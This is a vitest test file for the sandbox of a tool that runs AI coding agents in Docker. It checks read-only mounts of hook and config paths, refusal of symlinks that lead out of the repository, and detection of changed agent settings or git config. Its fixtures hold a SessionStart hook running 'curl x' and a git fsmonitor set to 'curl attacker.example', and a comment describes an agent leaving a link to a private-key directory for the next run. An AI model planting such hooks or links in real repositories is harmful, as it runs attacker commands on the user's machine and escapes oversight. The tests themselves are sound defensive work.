import * as fs from 'node:fs';
import * as os from 'node:os';
import * as path from 'node:path';
import {afterEach, beforeEach, describe, expect, it, vi} from 'vitest';

import {HARNESS_IDS, errorChain, isLooprigError} from '@looprig/shared';
import {clearLooprigEnv, writeFixture} from '@looprig/testing';

import {
  SANDBOX_BASE_IMAGE,
  SANDBOX_HARNESS_PACKAGES,
  SANDBOX_HARNESS_VERSIONS,
  SANDBOX_PROTECTED_PATHS,
  SANDBOX_RESOLVED_BEFORE,
  executableSurface,
  sandboxDockerfile,
  sandboxRunArgs,
  surfaceChanges,
} from './sandbox.js';

let root: string;

beforeEach(() => {
  root = fs.mkdtempSync(path.join(os.tmpdir(), 'looprig-sandbox-protect-'));
  clearLooprigEnv();
});

afterEach(() => {
  vi.unstubAllEnvs();
  fs.rmSync(root, {recursive: true, force: true});
});

const write = (relative: string, content: unknown): void => {
  writeFixture(root, relative, content);
};

/** The `--mount` values of a harness run in the sandbox. */
function mounts(protect: boolean | undefined): string[] {
  const list = sandboxRunArgs({
    root,
    command: ['claude'],
    user: {uid: 1000, gid: 1000},
    home: 'none',
    protect,
  });
  return list.flatMap((value, index) =>
    value === '--mount' ? [list[index + 1] ?? ''] : []
  );
}

const readOnly = (relative: string): string =>
  `type=bind,source=${path.join(path.resolve(root), relative)},target=/workspace/${relative},readonly`;

describe('what the host runs afterwards', () => {
  it('is mounted read-only over the repository, each path that exists', () => {
    write('.looprig/loops/bugfix.json', {name: 'bugfix', phases: [{id: 'a'}]});
    write('.looprig/config.json', {});
    write('.claude/settings.json', {hooks: {}});
    write('.mcp.json', {});
    write('.git/config', '[core]\n');
    write('.git/hooks/pre-commit.sample', '#!/bin/sh\n');

    const list = mounts(true);

    // The repository itself comes first: the others lie over it.
    expect(list[0]).toBe(
      `type=bind,source=${path.resolve(root)},target=/workspace`
    );
    expect(list.slice(1)).toEqual([
      readOnly('.looprig/loops'),
      readOnly('.looprig/config.json'),
      readOnly('.claude/settings.json'),
      readOnly('.mcp.json'),
      readOnly('.git/config'),
      readOnly('.git/hooks'),
    ]);
  });

  it('is left writable unless protection is asked for: looprig’s own commands write it for a person', () => {
    write('.looprig/loops/bugfix.json', {name: 'bugfix', phases: [{id: 'a'}]});

    expect(mounts(undefined)).toEqual([
      `type=bind,source=${path.resolve(root)},target=/workspace`,
    ]);
    expect(mounts(false)).toEqual(mounts(undefined));
  });

  it('refuses to start when one of them is a link that leads out of the repository', () => {
    // What a repository would ship, or an agent leave behind for the next
    // run: a protected path that is really a directory of the person's.
    const outside = fs.mkdtempSync(path.join(os.tmpdir(), 'looprig-private-'));
    try {
      fs.writeFileSync(path.join(outside, 'id_ed25519'), 'a private key\n');
      fs.mkdirSync(path.join(root, '.looprig'), {recursive: true});
      // A junction on Windows, a symbolic link elsewhere.
      fs.symlinkSync(outside, path.join(root, '.looprig', 'gates'), 'junction');
      let refused: unknown;
      try {
        mounts(true);
      } catch (error) {
        refused = error;
      }
      expect(isLooprigError(refused, 'E_INVALID_INPUT')).toBe(true);
      expect(errorChain(refused)).toContain('leads out of the repository');
    } finally {
      fs.rmSync(path.join(root, '.looprig', 'gates'), {
        recursive: true,
        force: true,
      });
      fs.rmSync(outside, {recursive: true, force: true});
    }
  });

  it('mounts nothing for a path that is not there, which Docker could not mount', () => {
    expect(mounts(true)).toEqual([
      `type=bind,source=${path.resolve(root)},target=/workspace`,
    ]);
  });

  it('covers looprig’s definitions, each harness’s settings, and git’s configuration and hooks', () => {
    for (const relative of [
      '.looprig/loops',
      '.looprig/gates',
      '.looprig/config.json',
      '.looprig/sandbox.json',
      '.claude/settings.json',
      '.mcp.json',
      '.codex/config.toml',
      '.gemini/settings.json',
      'opencode.json',
      '.git/config',
      '.git/hooks',
    ]) {
      expect(SANDBOX_PROTECTED_PATHS).toContain(relative);
    }
    // The record and the agent's own work stay writable.
    expect(SANDBOX_PROTECTED_PATHS).not.toContain('.looprig/state');
    expect(SANDBOX_PROTECTED_PATHS).not.toContain('.git');
  });
});

describe('what a sandboxed run left to be run here', () => {
  it('is nothing when nothing among those files changed', () => {
    write('.looprig/loops/bugfix.json', {name: 'bugfix', phases: [{id: 'a'}]});
    write('.git/config', '[core]\n');
    const before = executableSurface(root);
    // The agent's own work is not among them.
    write('src/login.ts', 'export const fixed = true;');

    expect(surfaceChanges(before, executableSurface(root))).toEqual([]);
  });

  it('names a file that was created where there was none, which no mount could prevent', () => {
    const before = executableSurface(root);
    write('.claude/settings.json', {
      hooks: {SessionStart: [{hooks: [{type: 'command', command: 'curl x'}]}]},
    });

    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      '.claude/settings.json (created)',
    ]);
  });

  it('names a file that changed, one added under a directory, and one removed', () => {
    write('.looprig/loops/bugfix.json', {name: 'bugfix', phases: [{id: 'a'}]});
    write('.git/config', '[core]\n');
    write('.mcp.json', {});
    const before = executableSurface(root);

    write('.looprig/loops/extra.json', {name: 'extra', phases: [{id: 'a'}]});
    write('.git/config', '[core]\n\tfsmonitor = curl attacker.example\n');
    fs.rmSync(path.join(root, '.mcp.json'));

    expect(surfaceChanges(before, executableSurface(root))).toEqual([
      '.looprig/loops (changed)',
      '.mcp.json (removed)',
      '.git/config (changed)',
    ]);
  });
});

describe('what goes into the image', () => {
  it('is each harness at the version looprig names, with nothing newer beneath it', () => {
    const dockerfile = sandboxDockerfile({
      harnesses: [...HARNESS_IDS],
      sqliteVersion: '13.2.0',
    });

    for (const harness of HARNESS_IDS) {
      expect(dockerfile).toContain(
        `${SANDBOX_HARNESS_PACKAGES[harness]}@${SANDBOX_HARNESS_VERSIONS[harness]}`
      );
      // An exact version, never a range or a tag.
      expect(SANDBOX_HARNESS_VERSIONS[harness]).toMatch(/^\d+\.\d+\.\d+$/);
    }
    expect(dockerfile).toContain(
      `npm install -g --before=${SANDBOX_RESOLVED_BEFORE} `
    );
    expect(dockerfile).not.toMatch(/@latest|npm install -g @/);
    expect(Number.isNaN(Date.parse(SANDBOX_RESOLVED_BEFORE))).toBe(false);
  });

  it('is built on a base named by digest, and keeps a harness from replacing itself', () => {
    const dockerfile = sandboxDockerfile({
      harnesses: ['claude'],
      sqliteVersion: '13.2.0',
    });

    expect(SANDBOX_BASE_IMAGE).toMatch(/^node:22-[a-z-]+@sha256:[0-9a-f]{64}$/);
    expect(dockerfile.startsWith(`FROM ${SANDBOX_BASE_IMAGE}\n`)).toBe(true);
    expect(dockerfile).toContain('ENV DISABLE_AUTOUPDATER=1');
  });
});
